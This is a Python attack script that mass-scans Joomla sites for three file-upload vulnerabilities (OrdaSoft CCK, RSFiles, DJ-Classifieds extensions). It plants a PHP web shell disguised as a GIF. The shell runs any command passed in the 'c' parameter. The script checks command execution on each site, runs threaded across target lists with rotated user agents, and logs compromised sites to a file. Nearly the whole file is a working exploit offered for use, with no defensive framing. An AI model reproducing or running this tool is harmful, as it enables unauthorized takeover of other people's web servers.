#!/usr/bin/env python3
# SangSenimanWartefak.py - Multi-CVE Joomla Upload Shell (multi-target, real exploit)
# CVE: 2026-102427 (OrdaSoft CCK), 2026-57827 (RSFiles), 2026-61424 (DJ-Classifieds)
# usage: python3 SangSenimanWartefak.py -u https://target
#        python3 SangSenimanWartefak.py -l targets.txt -t 20

import sys
import re
import random
import string
import time
import shutil
from argparse import ArgumentParser
from datetime import datetime
from threading import Thread, Lock
from queue import Queue, Empty

try:
    import requests
    from urllib3 import disable_warnings
    disable_warnings()
except ImportError:
    print("[-] pip install requests urllib3")
    sys.exit(1)

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/128.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/127.0 Safari/537.36",
]

# shell PHP minimal - marker RINSS buat verifikasi
SHELL = b"GIF89a;\n<?php echo 'POCBIT-OK'; if(isset($_GET['c'])){echo 'RINSS:'.shell_exec($_GET['c']);}?>"
VERIFY_MARKER = "POCBIT-OK"

OUTPUT = "success_shell.txt"
LOCK = Lock()


# ==================== ANSI COLORS ====================
class C:
    RESET = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"; BLUE = "\033[94m"
    MAGENTA = "\033[95m"; CYAN = "\033[96m"; WHITE = "\033[97m"
    BG_GREEN = "\033[102m"; BG_BLACK = "\033[40m"


def tw():
    try: return shutil.get_terminal_size((80, 20)).columns
    except Exception: return 80


class UI:
    def __init__(self):
        self.start = time.time()
        self.stats = {"scanned": 0, "shell": 0, "failed": 0, "skipped": 0}

    def banner(self):
        w = tw()
        print()
        print(f"{C.CYAN}╔{'═' * (w - 2)}╗{C.RESET}")
        print(f"{C.CYAN}║{C.RESET}{C.BOLD}{C.WHITE}{'SangSenimanWartefak'.center(w - 2)}{C.RESET}{C.CYAN}║{C.RESET}")
        print(f"{C.CYAN}║{C.RESET}{C.DIM}{'Multi-CVE Joomla Upload Shell  v2.0.0'.center(w - 2)}{C.RESET}{C.CYAN}║{C.RESET}")
        print(f"{C.CYAN}╠{'═' * (w - 2)}╣{C.RESET}")
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        print(f"{C.CYAN}║{C.RESET}{C.WHITE}{f'Author: SangSenimanWartefak  │  {now}'.center(w - 2)}{C.RESET}{C.CYAN}║{C.RESET}")
        print(f"{C.CYAN}╚{'═' * (w - 2)}╝{C.RESET}")
        print()

    def target_header(self, target, index, total):
        w = tw()
        print()
        print(f"{C.MAGENTA}┌{'─' * (w - 2)}┐{C.RESET}")
        left = f" [{index}/{total}] "
        right = f" {datetime.now().strftime('%H:%M:%S')} "
        mid = " TARGET "
        pad = (w - 2 - len(left) - len(right) - len(mid)) // 2
        print(f"{C.MAGENTA}│{C.RESET}{C.BOLD}{C.WHITE}{left}{'─' * pad}{mid}{'─' * pad}{right}{C.RESET}{C.MAGENTA}│{C.RESET}")
        print(f"{C.MAGENTA}│{C.RESET}  {C.CYAN}▸{C.RESET} {C.BOLD}{C.WHITE}{target}{C.RESET}")
        print(f"{C.MAGENTA}└{'─' * (w - 2)}┘{C.RESET}")

    def phase(self, name, status):
        if status == "ok":
            print(f"  {C.GREEN}✓{C.RESET} {C.BOLD}{C.GREEN}{name}{C.RESET} {C.GREEN}[OK]{C.RESET}")
        elif status == "fail":
            print(f"  {C.RED}✗{C.RESET} {C.DIM}{name}{C.RESET} {C.DIM}[FAIL]{C.RESET}")
        elif status == "skip":
            print(f"  {C.DIM}○{C.RESET} {C.DIM}{name} [SKIP]{C.RESET}")

    def detail(self, key, value, color=None):
        color = color or C.WHITE
        print(f"      {C.CYAN}├─{C.RESET} {C.DIM}{key:<14}{C.RESET} {color}{value}{C.RESET}")

    def success_panel(self, target, cve, shell_url, output):
        w = tw()
        print()
        print(f"{C.GREEN}╔{'═' * (w - 2)}╗{C.RESET}")
        title = " ✓ SHELL UPLOADED "
        print(f"{C.GREEN}║{C.RESET}{C.BG_GREEN}{C.BLACK}{C.BOLD}{title.center(w - 2)}{C.RESET}{C.GREEN}║{C.RESET}")
        print(f"{C.GREEN}╠{'═' * (w - 2)}╣{C.RESET}")
        for k, v, col in [("Target", target, C.WHITE), ("CVE", cve, C.YELLOW),
                          ("Shell", shell_url, C.CYAN), ("Output", output, C.GREEN)]:
            line = f"  {C.BOLD}{k:<8}{C.RESET}: {col}{v}{C.RESET}"
            pad = max(0, w - 2 - len(f"  {k:<8}: {v}"))
            print(f"{C.GREEN}║{C.RESET}{line}{' ' * pad}{C.GREEN}║{C.RESET}")
        print(f"{C.GREEN}╚{'═' * (w - 2)}╝{C.RESET}")

    def fail_panel(self, target, reason):
        print(f"  {C.RED}✗{C.RESET} {C.WHITE}{target}{C.RESET} → {C.DIM}{reason}{C.RESET}")

    def progress(self, done, total):
        w = min(40, tw() - 30)
        pct = done / total if total else 0
        filled = int(w * pct)
        bar = f"{C.GREEN}{'█' * filled}{C.DIM}{'░' * (w - filled)}{C.RESET}"
        elapsed = time.time() - self.start
        rate = done / elapsed if elapsed > 0 else 0
        eta = (total - done) / rate if rate > 0 else 0
        print(f"\r  {C.CYAN}[{bar}{C.CYAN}]{C.RESET} {C.BOLD}{done}/{total}{C.RESET} "
              f"{C.DIM}({pct*100:.0f}%) ETA {int(eta)}s{C.RESET}", end="", flush=True)
        if done >= total:
            print()

    def summary(self):
        w = tw()
        elapsed = time.time() - self.start
        print()
        print(f"{C.CYAN}╔{'═' * (w - 2)}╗{C.RESET}")
        print(f"{C.CYAN}║{C.RESET}{C.BOLD}{C.WHITE}{'SCAN COMPLETE'.center(w - 2)}{C.RESET}{C.CYAN}║{C.RESET}")
        print(f"{C.CYAN}╠{'═' * (w - 2)}╣{C.RESET}")
        for k, v, col in [("Total", self.stats["scanned"], C.WHITE),
                          ("Shell", self.stats["shell"], C.GREEN),
                          ("Failed", self.stats["failed"], C.RED),
                          ("Skipped", self.stats["skipped"], C.DIM),
                          ("Time", f"{elapsed:.1f}s", C.CYAN),
                          ("Rate", f"{self.stats['scanned']/elapsed:.2f} t/s" if elapsed else "0", C.CYAN)]:
            line = f"  {C.BOLD}{k:<10}{C.RESET} {col}{v}{C.RESET}"
            pad = max(0, w - 2 - len(f"  {k:<10} {v}"))
            print(f"{C.CYAN}║{C.RESET}{line}{' '*pad}{C.CYAN}║{C.RESET}")
        print(f"{C.CYAN}╚{'═' * (w - 2)}╝{C.RESET}")
        print()


UI_INST = UI()


def log(tag, msg):
    c = {"+": C.GREEN, "-": C.RED, "*": C.BLUE, "!": C.YELLOW}.get(tag, "")
    print(f"{c}[{tag}]{C.RESET} {msg}", flush=True)


def sess():
    s = requests.Session()
    s.trust_env = False
    s.verify = False
    s.headers.update({"User-Agent": random.choice(UA_LIST)})
    return s


def rand_name(ext=".php"):
    return "ssw_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8)) + ext


def verify_shell(url, timeout=10):
    try:
        r = sess().get(url, timeout=timeout)
        if VERIFY_MARKER in r.text:
            # coba execute
            try:
                r2 = sess().get(url + "?c=id", timeout=timeout)
                if "RINSS:" in r2.text:
                    return r2.text.split("RINSS:")[1].split("<")[0].strip()[:120]
            except Exception:
                pass
            return "verified"
    except Exception:
        pass
    return None


# ==================== CVE-2026-102427 (OrdaSoft OS CCK) ====================
def cve_102427(base, debug=False):
    UI_INST.phase("CVE-2026-102427 (OrdaSoft)", "running" if False else "skip")
    s = sess()
    try:
        r = s.get(base + "/index.php?option=com_os_cck", timeout=10)
        if debug:
            print(f"    [debug] com_os_cck -> {r.status_code}")
        if r.status_code >= 500:
            return None
    except Exception:
        return None

    name = rand_name()
    try:
        files = {"file": (name, SHELL, "image/gif")}
        r = s.post(base + "/index.php?option=com_os_cck&task=getContent", files=files, timeout=30)
        if debug:
            print(f"    [debug] upload -> {r.status_code}")
        if r.status_code not in (200, 201):
            return None
    except Exception:
        return None

    # extract shell path dari response
    candidates = []
    for m in re.finditer(r'https?://[^\s"\']+\.php', r.text):
        candidates.append(m.group(0))
    for path in ["/site/" + name, "/images/" + name, "/" + name,
                 "/components/com_os_cck/site/" + name, "/components/com_os_cck/" + name]:
        candidates.append(base + path)

    for url in candidates:
        out = verify_shell(url)
        if out:
            return ("CVE-2026-102427", url, out)
    return None


# ==================== CVE-2026-57827 (RSFiles) ====================
def cve_57827(base, debug=False):
    s = sess()
    try:
        r = s.get(base + "/index.php?option=com_rsfiles", timeout=10)
        if debug:
            print(f"    [debug] com_rsfiles -> {r.status_code}")
        if r.status_code >= 500:
            return None
    except Exception:
        return None

    name = rand_name()
    try:
        files = {"file": (name, SHELL, "application/x-php")}
        r = s.post(base + "/index.php?option=com_rsfiles&task=rsfiles.upload",
                   files=files, data={"folder": "", "overwrite": "1"}, timeout=20)
        if r.status_code not in (200, 201):
            return None
    except Exception:
        return None

    for dest in ["/downloads/", "/components/com_rsfiles/downloads/", "/"]:
        out = verify_shell(base + dest + name)
        if out:
            return ("CVE-2026-57827", base + dest + name, out)
    return None


# ==================== CVE-2026-61424 (DJ-Classifieds) ====================
def cve_61424(base, debug=False):
    s = sess()
    try:
        r = s.get(base + "/components/com_djclassifieds/", timeout=10)
        if debug:
            print(f"    [debug] com_djclassifieds -> {r.status_code}")
        if r.status_code >= 500:
            return None
    except Exception:
        return None

    name = rand_name()
    try:
        files = {"file": (name, SHELL, "image/gif")}
        r = s.post(base + "/index.php?option=com_djclassifieds&task=imageupload&name=" + name,
                   files=files, timeout=20)
        if r.status_code not in (200, 201, 204):
            return None
    except Exception:
        return None

    out = verify_shell(base + "/tmp/djupload/" + name)
    if out:
        return ("CVE-2026-61424", base + "/tmp/djupload/" + name, out)
    return None


CVE_LIST = [
    ("CVE-2026-102427", cve_102427),
    ("CVE-2026-57827", cve_57827),
    ("CVE-2026-61424", cve_61424),
]


def process_target(target, index, total, debug=False):
    target = target.strip().rstrip("/")
    if not target.startswith("http"):
        target = "http://" + target

    UI_INST.target_header(target, index, total)
    UI_INST.stats["scanned"] += 1

    # cek Joomla dulu
    try:
        r = sess().get(target, timeout=10)
        body = (r.text or "").lower()
        if "joomla" not in body and "/media/system/js/" not in body and "/components/com_" not in body:
            UI_INST.phase("Detecting Joomla", "fail")
            UI_INST.fail_panel(target, "not Joomla")
            UI_INST.stats["failed"] += 1
            return None
        UI_INST.phase("Detecting Joomla", "ok")
    except Exception:
        UI_INST.phase("Detecting Joomla", "fail")
        UI_INST.fail_panel(target, "unreachable")
        UI_INST.stats["failed"] += 1
        return None

    # coba tiap CVE
    for cve_id, fn in CVE_LIST:
        try:
            res = fn(target, debug)
            if res:
                cve, shell_url, out = res
                UI_INST.phase(cve, "ok")
                UI_INST.detail("Shell", shell_url, C.GREEN)
                UI_INST.detail("Output", out, C.CYAN)
                UI_INST.success_panel(target, cve, shell_url, out)
                with LOCK:
                    with open(OUTPUT, "a") as f:
                        f.write(f"{target} | {shell_url} | {cve} | {out}\n")
                UI_INST.stats["shell"] += 1
                return res
        except Exception as e:
            if debug:
                print(f"    [debug] {cve_id} error: {e}")

    UI_INST.fail_panel(target, "all CVE failed")
    UI_INST.stats["failed"] += 1
    return None


def main():
    ap = ArgumentParser(description="SangSenimanWartefak - Multi-CVE Joomla Upload Shell")
    ap.add_argument("-u", "--url", help="single target")
    ap.add_argument("-l", "--list", help="targets file (satu URL per baris)")
    ap.add_argument("-t", "--threads", type=int, default=10)
    ap.add_argument("-d", "--debug", action="store_true")
    args = ap.parse_args()

    targets = []
    if args.url:
        targets.append(args.url)
    if args.list:
        with open(args.list) as f:
            targets += [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]

    if not targets:
        ap.print_help()
        sys.exit(1)

    UI_INST.banner()
    total = len(targets)

    if total == 1:
        process_target(targets[0], 1, 1, args.debug)
    else:
        q = Queue()
        for i, t in enumerate(targets, 1):
            q.put((i, t))

        def worker():
            while True:
                try:
                    i, t = q.get_nowait()
                except Empty:
                    return
                try:
                    process_target(t, i, total, args.debug)
                except Exception:
                    pass
                UI_INST.progress(UI_INST.stats["scanned"], total)

        threads = [Thread(target=worker, daemon=True) for _ in range(min(args.threads, total))]
        for th in threads:
            th.start()
        for th in threads:
            th.join()

    UI_INST.progress(UI_INST.stats["scanned"], total)
    UI_INST.summary()


if __name__ == "__main__":
    main()
